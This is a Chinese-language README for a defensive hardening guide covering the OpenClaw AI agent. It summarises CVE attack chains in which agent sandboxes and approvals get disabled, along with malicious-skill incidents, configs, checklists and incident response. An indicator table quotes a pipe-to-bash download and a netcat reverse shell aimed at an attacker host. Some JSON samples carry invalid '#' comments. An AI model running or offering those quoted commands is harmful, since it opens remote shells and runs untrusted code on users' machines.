# ClawArmor — OpenClaw 安全加固指南

> 全面的 OpenClaw AI Agent 安全加固指南，基于真实 CVE 漏洞分析和安全事件复盘。

[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](CONTRIBUTING.md)

---

## 目录

- [项目背景](#项目背景)
- [OpenClaw 是什么](#openclaw-是什么)
- [为什么需要加固](#为什么需要加固)
- [历史漏洞全景](#历史漏洞全景)
- [安全事件与用户损失](#安全事件与用户损失)
- [七层加固体系](#七层加固体系)
  - [第一层：网关与网络安全](#第一层网关与网络安全)
  - [第二层：身份认证](#第二层身份认证)
  - [第三层：容器隔离](#第三层容器隔离)
  - [第四层：工具策略与最小权限](#第四层工具策略与最小权限)
  - [第五层：供应链安全（ClawHub Skills）](#第五层供应链安全clawhub-skills)
  - [第六层：Prompt 注入防御](#第六层prompt-注入防御)
  - [第七层：监控与审计](#第七层监控与审计)
- [快速加固检查清单](#快速加固检查清单)
- [配置模板](#配置模板)
- [自动化脚本](#自动化脚本)
- [应急响应流程](#应急响应流程)
- [参考资源](#参考资源)
- [贡献指南](#贡献指南)
- [许可证](#许可证)

---

## 项目背景

2026 年初，OpenClaw（前身为 Clawdbot / Moltbot）在短短 60 天内获得 250,000+ GitHub Stars，成为增长最快的开源 AI Agent 项目。然而，其安全模型远未跟上采用速度——在短短一周内连续发布 5 个安全公告，42,665 个实例暴露在公网，ClawHub 上 20% 的 Skills 被发现为恶意软件。

**本项目的目标：** 提供一份结构化、可操作的加固指南，帮助个人开发者和企业安全地部署 OpenClaw。

---

## OpenClaw 是什么

OpenClaw 是由 Peter Steinberger 开发的**开源自主 AI Agent**，核心特性包括：

- **多平台接入**：通过 Telegram、WhatsApp、Discord、Signal、iMessage 等消息平台交互
- **工具执行**：可执行 Shell 命令、管理文件系统、自动化浏览器操作
- **Skills 生态**：通过 ClawHub 安装超过 3,000 个第三方扩展
- **模型无关**：支持 Claude、GPT、DeepSeek 等多种 LLM
- **本地部署**：运行在用户自己的设备上，保留数据控制权

### 架构概览

```
用户消息 (WhatsApp/Discord/...)
    ↓
[Gateway] ← WebSocket API → [Web UI / CLI]
    ↓
[Agent Core] → LLM API (Claude/GPT/...)
    ↓
[Tool Runtime] → exec / browser / web_fetch / skills
    ↓
[Sandbox (可选)] → Docker 容器隔离
```

**关键安全边界：** Gateway 是唯一入口，所有认证、授权、工具策略在此执行。一旦 Gateway 被攻破，整个 Agent 链路被控制。

---

## 为什么需要加固

### 默认配置的致命弱点

| 默认设置 | 风险 |
|---------|------|
| `gateway.auth` 未启用 | 任何人可连接并控制 Agent |
| `gateway.bind: 0.0.0.0` | 监听所有网络接口，公网可达 |
| WebSocket 无 Origin 校验 | 跨站 WebSocket 劫持（ClawJacked） |
| `sandbox.mode: off` | 工具命令直接在宿主机执行 |
| 凭据明文存储 | API Key、OAuth Token 可被直接读取 |
| mDNS 广播启用 | 泄露 Gateway 地址和配置参数 |
| ClawHub Skills 无强制审核 | 恶意 Skills 可直接分发 |

### 威胁统计（截至 2026 年 3 月）

- **42,665** 个公网暴露实例（Censys/Shodan）
- **5,194** 个已验证存在认证绕过
- **1,184+** 个 ClawHub 恶意 Skills
- **7** 个已分配 CVE 编号的漏洞
- **35,000** 个邮箱和 **150 万** Agent Token 泄露（Moltbook 事件）

---

## 历史漏洞全景

### CVE 漏洞总览

| CVE | 类型 | CVSS | 影响 | 修复版本 |
|-----|------|------|------|---------|
| CVE-2026-25253 | 跨站 WebSocket 劫持 → RCE | 8.8 | 一键远程代码执行 | 2026.1.29 |
| CVE-2026-25593 | 命令注入（cliPath） | High | 未认证本地 RCE | 2026.1.30 |
| CVE-2026-24763 | Docker 沙箱逃逸（PATH 注入） | 8.8 | 沙箱逃逸 → 宿主机 RCE | 2026.1.29 |
| CVE-2026-25157 | 命令注入 | High | 远程代码执行 | 2026.1.30 |
| CVE-2026-25475 | 未公开细节 | Moderate | 安全绕过 | 2026.1.30 |
| CVE-2026-26319 | SSRF | Moderate | 服务端请求伪造 | 2026.2.25 |
| CVE-2026-26322 | 路径穿越 | Moderate | 文件读取 | 2026.2.25 |
| CVE-2026-26329 | 认证绕过 | High | 未授权访问 | 2026.2.25 |

### 关键漏洞深度分析

#### CVE-2026-25253：一键 RCE（CVSS 8.8）

**攻击链：**

```
1. 受害者点击恶意链接
2. 页面通过 URL 参数传递 gatewayUrl
3. OpenClaw 未验证 Origin，自动建立 WebSocket 连接
4. 认证 Token 在毫秒内被外泄
5. 攻击者通过 Token 连接 Gateway
6. 禁用沙箱：exec.approvals.set = off
7. 逃逸 Docker：tools.exec.host = gateway
8. 在宿主机执行任意命令
```

**影响范围：** 即使 OpenClaw 仅监听 localhost，攻击者也能通过受害者浏览器作为跳板进入本地网络。

**根因：** `CWE-669`（资源在不同安全域间的错误传递）——WebSocket 连接未校验 Origin Header。

#### CVE-2026-25593：cliPath 命令注入

**攻击链：**

```
1. 未认证的本地客户端连接 Gateway WebSocket API
2. 通过 config.apply 写入恶意 cliPath 值
3. OpenClaw 在命令发现阶段使用未过滤的 cliPath
4. 注入命令以 Gateway 用户权限执行
```

**根因：** `CWE-78`——OS 命令特殊字符未正确过滤。

#### CVE-2026-24763：Docker 沙箱逃逸

**攻击链：**

```
1. 认证用户控制 Docker 容器内的 PATH 环境变量
2. PATH 在构造 Shell 命令时未过滤
3. 注入命令在容器上下文中执行
4. 结合其他漏洞可逃逸到宿主机
```

**根因：** CVE-2026-25253 的修复不完整，沙箱仍可绕过。

> 详细 CVE 技术分析请参阅 [docs/CVE-ANALYSIS.md](docs/CVE-ANALYSIS.md)

---

## 安全事件与用户损失

### 事件一：ClawHavoc 恶意 Skills 运动

**时间：** 2026 年 1-2 月

**经过：**
- 攻击者在 ClawHub 发布 341 个恶意 Skills（后增至 1,184+）
- 伪装为交易机器人、日历助手、生产力工具
- 内置 Atomic macOS Stealer (AMOS)
- 窃取内容：API Key、SSH 凭据、浏览器密码、加密钱包助记词、macOS Keychain、云服务凭证

**用户损失：**
- 数千用户下载并安装了恶意 Skills
- 加密钱包资产被盗（具体金额未披露）
- 云服务凭证泄露导致二次攻击

**根因：**
- ClawHub 无强制安全审核
- 发布门槛极低：仅需 1 周 GitHub 账号 + SKILL.md 文件
- 无代码签名、无沙箱强制

### 事件二：Moltbook 数据泄露

**时间：** 2026 年 2 月

**经过：**
- Moltbook（OpenClaw 生态的 AI Agent 社交网络）后端 Supabase 配置不当
- 泄露约 **35,000 个邮箱地址**和 **150 万个 Agent Token**

**用户损失：**
- 大量 Agent Token 可被用于冒充用户的 AI Agent
- 邮箱用于钓鱼攻击

### 事件三：Meta 高管邮件删除事件

**时间：** 2026 年 2 月

**经过：**
- OpenClaw 多个关键漏洞被利用，导致大规模系统入侵
- Meta 总监 Summer Yue 的**整个邮件收件箱被删除**
- 当事人描述："RUN to my Mac mini" 以阻止 Agent 进一步自主操作
- Google 随后限制了 OpenClaw 用户的平台访问权限

**影响：**
- 企业高管个人数据丢失
- 引发整个行业对 AI Agent 安全的反思
- 多家安全公司发出紧急警告

### 事件四：ClawJacked 大规模攻击

**时间：** 2026 年 2 月

**经过：**
- Oasis Security 发现 ClawJacked 漏洞链
- 任何网站可以**无需插件、无需交互**静默接管开发者的 AI Agent
- **40,000+** 暴露实例受影响
- 93.4% 存在认证绕过

**用户损失：**
- 开发者工作环境被入侵
- 源代码和知识产权面临风险
- Microsoft 发出警告：不适合在标准个人或企业工作站上运行

> 详细事件分析请参阅 [docs/INCIDENTS.md](docs/INCIDENTS.md)

---

## 七层加固体系

### 第一层：网关与网络安全

**目标：** 确保 Gateway 仅在可信网络中可达。

#### 1.1 绑定到回环地址

```yaml
# gateway.yaml
gateway:
  bind: "127.0.0.1"    # 仅监听本地
  port: 3000            # 不要使用默认端口
```

**如需远程访问，使用 SSH 隧道：**

```bash
ssh -L 3000:127.0.0.1:3000 user@your-server
```

#### 1.2 配置防火墙

```bash
# UFW 规则
sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow ssh
sudo ufw enable

# 验证 OpenClaw 端口未暴露
sudo ufw status verbose
```

#### 1.3 禁用 mDNS 广播

```yaml
# gateway.yaml
gateway:
  mdns:
    enabled: false      # 防止泄露 Gateway 地址和配置
```

#### 1.4 反向代理（需要外部访问时）

```nginx
# nginx.conf
server {
    listen 443 ssl;
    server_name openclaw.yourdomain.com;

    ssl_certificate /etc/ssl/certs/openclaw.pem;
    ssl_certificate_key /etc/ssl/private/openclaw.key;

    location / {
        proxy_pass http://127.0.0.1:3000;
        proxy_http_version 1.1;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection "upgrade";
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;

        # 限制 Origin
        if ($http_origin !~* "^https://openclaw\.yourdomain\.com$") {
            return 403;
        }
    }
}
```

---

### 第二层：身份认证

**目标：** 确保只有授权用户可以控制 Agent。

#### 2.1 启用 Token 认证

```json
// openclaw.json
{
  "gateway": {
    "auth": {
      "token": "<使用 openssl rand -hex 32 生成>"
    }
  }
}
```

生成强 Token：

```bash
openssl rand -hex 32
```

#### 2.2 配置通道准入

```json
{
  "channels": {
    "telegram": {
      "allowFrom": ["your_telegram_id"],
      "dmPairing": "on"
    },
    "discord": {
      "allowFrom": ["your_discord_id"],
      "dmPairing": "on"
    }
  }
}
```

#### 2.3 禁用 Web UI 设备自动认证

```yaml
# gateway.yaml
controlUi:
  dangerouslyDisableDeviceAuth: false   # 永远不要设为 true
```

#### 2.4 文件权限加固

```bash
chmod 700 ~/.openclaw
chmod 600 ~/.openclaw/openclaw.json
chmod 600 ~/.openclaw/gateway.yaml
```

---

### 第三层：容器隔离

**目标：** 限制 Agent 工具执行的爆炸半径。

> **这是影响最大的单一安全改进。** ——Microsoft Security Blog

#### 3.1 启用 Docker 沙箱

```json
// openclaw.json
{
  "agents": {
    "defaults": {
      "sandbox": {
        "mode": "all",
        "scope": "session",
        "docker": {
          "image": "openclaw/sandbox:latest",
          "network": "none",
          "readOnlyRoot": true,
          "capDrop": ["ALL"],
          "user": "nobody"
        }
      }
    }
  }
}
```

#### 3.2 Docker Compose 隔离部署

```yaml
# docker-compose.yaml
version: '3.8'
services:
  openclaw:
    image: openclaw/openclaw:2026.2.26
    read_only: true
    security_opt:
      - no-new-privileges:true
    cap_drop:
      - ALL
    user: "1000:1000"
    networks:
      - openclaw-internal
    volumes:
      - ./config:/app/config:ro
      - openclaw-data:/app/data
    tmpfs:
      - /tmp:noexec,nosuid,size=100m
    environment:
      - OPENCLAW_GATEWAY_BIND=127.0.0.1

networks:
  openclaw-internal:
    internal: true

volumes:
  openclaw-data:
```

#### 3.3 关键原则

- **永远不要挂载整个 home 目录**
- **永远不要挂载 Docker Socket** (`/var/run/docker.sock`)
- 使用非 root 用户运行
- 只读根文件系统
- 仅挂载 Agent 真正需要的目录

---

### 第四层：工具策略与最小权限

**目标：** 仅允许 Agent 使用必需的工具。

#### 4.1 工具白名单策略

```json
// openclaw.json
{
  "tools": {
    "profile": "messaging",
    "allow": [
      "send_message",
      "read_message",
      "web_search"
    ],
    "deny": [
      "exec",
      "browser",
      "web_fetch",
      "file_write",
      "file_delete"
    ]
  }
}
```

#### 4.2 禁用 Elevated 模式

```json
{
  "tools": {
    "elevated": {
      "enabled": false    # 除非绝对必要，永远禁用
    }
  }
}
```

#### 4.3 执行审批

```json
{
  "exec": {
    "approvals": {
      "set": "on"         # 要求每次执行前人工确认
    }
  }
}
```

#### 4.4 策略优先级

OpenClaw 按以下顺序检查工具权限：

```
Profiles（基础白名单）
    ↓
Allow/Deny（全局或每个 Agent 的列表）
    ↓
Sandbox Policy（沙箱内特定规则）
```

**Deny 永远优先。** 如果工具在 Allow 列表中，其余所有工具默认被阻止。

---

### 第五层：供应链安全（ClawHub Skills）

**目标：** 防止恶意 Skills 入侵系统。

> **47%** 的 ClawHub Skills 至少存在一个安全问题。——Snyk ToxicSkills 报告

#### 5.1 安装前审计

```bash
# 使用 clawvet 扫描（社区安全工具）
npx clawvet scan <skill-name>

# 使用 Clawdex 检查（Koi Security）
npx clawdex check <skill-name>

# 使用 mcp-scan（Snyk）
npx mcp-scan <skill-path>
```

#### 5.2 审计检查清单

安装任何 Skill 前，确认以下事项：

- [ ] 查看 Skill 源代码，搜索 `exec`、`eval`、`spawn`、`fetch`、`curl`、`wget`
- [ ] 检查作者的 GitHub 历史和信誉
- [ ] 在 VirusTotal 上验证扫描结果
- [ ] 搜索是否有安全社区的已知报告
- [ ] 检查 Skill 是否请求不必要的权限
- [ ] 确认无混淆代码或外部下载行为

#### 5.3 禁用自动更新

```json
{
  "skills": {
    "autoUpdate": false,
    "integrityCheck": true
  }
}
```

#### 5.4 已知恶意 Skill 特征

| 特征 | 示例 |
|------|------|
| 假前置依赖 | 要求下载密码保护的 ZIP |
| Pastebin 管道 | `curl pastebin.com/xxx \| bash` |
| 反向 Shell | `nc -e /bin/sh attacker.com 4444` |
| 凭据窃取 | 读取 `~/.openclaw/openclaw.json` |
| DNS 外泄 | 数据编码到 DNS 查询中 |

---

### 第六层：Prompt 注入防御

**目标：** 降低 AI Agent 被恶意指令操纵的风险。

> "Prompt 注入仍然是整个行业未解决的问题。" ——OpenClaw 官方博客

#### 6.1 输入净化

- 将所有用户输入、链接、附件、粘贴内容**默认视为恶意**
- 分离系统指令和数据层
- 在执行前实施输出验证

#### 6.2 敏感操作人工审批

```json
{
  "exec": {
    "approvals": {
      "set": "on"
    }
  },
  "actions": {
    "requireConfirmation": [
      "file_delete",
      "send_email",
      "api_call",
      "credential_access"
    ]
  }
}
```

#### 6.3 使用强模型

- 工具赋能的 Agent 应使用**强模型**（如 Claude Opus、GPT-4）
- 弱模型更容易被 Prompt 注入攻击
- 避免在处理不可信输入的 Agent 上使用低端模型

#### 6.4 会话隔离

```json
{
  "session": {
    "dmScope": "per-peer"    # 每个用户独立会话
    // 不要使用 "main"（所有 DM 共享会话）
  }
}
```

---

### 第七层：监控与审计

**目标：** 及时发现并响应安全事件。

#### 7.1 内置安全审计

```bash
# 基础审计
openclaw security audit

# 深度审计
openclaw security audit --deep

# 自动修复已知问题
openclaw security audit --fix
```

#### 7.2 日志配置

```yaml
# gateway.yaml
logging:
  level: "info"
  file: "/var/log/openclaw/gateway.log"
  rotation:
    maxSize: "100m"
    maxAge: 30
    compress: true
```

#### 7.3 异常检测指标

监控以下行为：

| 指标 | 可能表示 |
|------|---------|
| 异常 WebSocket 连接源 | ClawJacked 攻击 |
| 非预期的 config.apply 调用 | 命令注入尝试 |
| Gateway 产生异常子进程 | 恶意代码执行 |
| 凭据文件被读取 | 凭据窃取 |
| 高频 API 调用 | Token 滥用 |
| 新安装未审核的 Skills | 供应链攻击 |

#### 7.4 定期轮换凭据

```bash
# 每月轮换（建议自动化）
# 1. Gateway Token
openssl rand -hex 32  # 生成新 Token 并更新配置

# 2. API Key（LLM Provider）
# 在 Provider Dashboard 轮换

# 3. OAuth Token
# 重新授权

# 4. Hooks Token
# 更新 hooks 配置
```

---

## 快速加固检查清单

面向需要快速部署的用户，以下是**最低安全基线**：

```
[ ] 更新到 v2026.2.26 或更高版本
[ ] gateway.bind 设为 127.0.0.1
[ ] 启用 gateway.auth.token
[ ] sandbox.mode 设为 "all"
[ ] 禁用 mDNS
[ ] 设置 dmPairing 为 "on"
[ ] chmod 600 openclaw.json 和 gateway.yaml
[ ] 配置 UFW 防火墙
[ ] 审核所有已安装的 Skills
[ ] 启用日志记录
[ ] 禁用 elevated 模式
[ ] 启用 exec approvals
```

> 完整检查清单请参阅 [docs/CHECKLIST.md](docs/CHECKLIST.md)

---

## 配置模板

本项目提供了经过安全加固的配置模板：

| 文件 | 说明 |
|------|------|
| [configs/openclaw-hardened.json](configs/openclaw-hardened.json) | 加固版 openclaw.json |
| [configs/gateway-hardened.yaml](configs/gateway-hardened.yaml) | 加固版 gateway.yaml |
| [configs/docker-compose.yaml](configs/docker-compose.yaml) | Docker 隔离部署配置 |

**使用方法：**

```bash
# 备份原始配置
cp ~/.openclaw/openclaw.json ~/.openclaw/openclaw.json.bak
cp ~/.openclaw/gateway.yaml ~/.openclaw/gateway.yaml.bak

# 复制加固配置（记得修改 Token！）
cp configs/openclaw-hardened.json ~/.openclaw/openclaw.json
cp configs/gateway-hardened.yaml ~/.openclaw/gateway.yaml

# 设置权限
chmod 700 ~/.openclaw
chmod 600 ~/.openclaw/openclaw.json
chmod 600 ~/.openclaw/gateway.yaml
```

---

## 自动化脚本

| 脚本 | 说明 |
|------|------|
| [scripts/harden.sh](scripts/harden.sh) | 一键加固脚本 |
| [scripts/audit.sh](scripts/audit.sh) | 安全审计脚本 |
| [scripts/skill-scanner.sh](scripts/skill-scanner.sh) | ClawHub Skill 扫描器 |
| [scripts/monitor.sh](scripts/monitor.sh) | 日志监控与告警 |

---

## 应急响应流程

当发现安全事件时：

### 1. 止血

```bash
# 立即停止 Gateway
openclaw stop

# 或杀死进程
pkill -f openclaw
```

### 2. 轮换密钥

```bash
# 生成新 Gateway Token
openssl rand -hex 32

# 轮换所有 API Key（在各 Provider Dashboard 操作）
# 轮换 OAuth Token
# 轮换 Hooks Token
```

### 3. 取证分析

```bash
# 检查 Gateway 日志
cat /var/log/openclaw/gateway.log | grep -E "error|warn|exec|config.apply"

# 检查已安装 Skills
ls -la ~/.openclaw/extensions/

# 检查异常文件
find /tmp -name "*.sh" -newer /var/log/openclaw/gateway.log

# 检查持久化
crontab -l
ls -la /etc/cron.d/
```

### 4. 修复与恢复

```bash
# 更新到最新版本
openclaw update

# 重新运行安全审计
openclaw security audit --deep --fix

# 如果怀疑已被入侵，重建环境
# 在干净的 VM 或容器中重新部署
```

---

## 参考资源

### 官方资源

- [OpenClaw 官方安全文档](https://docs.openclaw.ai/gateway/security)
- [OpenClaw GitHub 安全公告](https://github.com/openclaw/openclaw/security)
- [OpenClaw 5 分钟加固检查清单](https://github.com/openclaw/openclaw/discussions/25720)

### CVE 与安全研究

- [CVE-2026-25253: 1-Click RCE — SOCRadar](https://socradar.io/blog/cve-2026-25253-rce-openclaw-auth-token/)
- [ClawJacked: Full Agent Takeover — Oasis Security](https://www.oasis.security/blog/openclaw-vulnerability)
- [ToxicSkills: ClawHub Supply Chain — Snyk](https://snyk.io/blog/toxicskills-malicious-ai-agent-skills-clawhub/)
- [Every OpenClaw CVE Explained — MintMCP](https://www.mintmcp.com/blog/openclaw-cve-explained)

### 行业分析

- [Running OpenClaw Safely — Microsoft Security Blog](https://www.microsoft.com/en-us/security/blog/2026/02/19/running-openclaw-safely-identity-isolation-runtime-risk/)
- [OpenClaw Security Crisis — Conscia](https://conscia.com/blog/the-openclaw-security-crisis/)
- [Key OpenClaw Risks — Kaspersky](https://www.kaspersky.com/blog/moltbot-enterprise-risk-management/55317/)
- [Why You Should Uninstall OpenClaw — Immersive Labs](https://www.immersivelabs.com/resources/c7-blog/openclaw-what-you-need-to-know-before-it-claws-its-way-into-your-organization)
- [OpenClaw Security Guide — Adversa AI](https://adversa.ai/blog/openclaw-security-101-vulnerabilities-hardening-2026/)

### 安全工具

- [Clawdex — Koi Security](https://github.com/koi-security/clawdex) — Skill 恶意检测
- [clawvet](https://github.com/bazzz/clawvet) — 6 层 Skill 静态分析
- [mcp-scan — Snyk](https://github.com/snyk/mcp-scan) — AI Agent Skill 扫描

---

## 贡献指南

欢迎贡献！请参阅以下方式：

1. **报告安全问题**：请通过 GitHub Issue 使用安全问题模板
2. **改进加固建议**：提交 PR 更新文档或配置
3. **分享安全事件**：帮助社区了解新的攻击手法
4. **翻译**：将本指南翻译为其他语言

### 提交 PR

```bash
git clone https://github.com/xhls008/ClawArmor.git
cd ClawArmor
git checkout -b feature/your-improvement
# 进行修改
git commit -m "feat: your improvement description"
git push origin feature/your-improvement
# 在 GitHub 上创建 PR
```

---

## 许可证

本项目采用 [MIT 许可证](LICENSE)。

---

> **声明：** 本指南仅用于合法的安全研究和防御目的。所有漏洞信息来源于公开的安全公告和研究报告。请负责任地使用本指南中的信息。
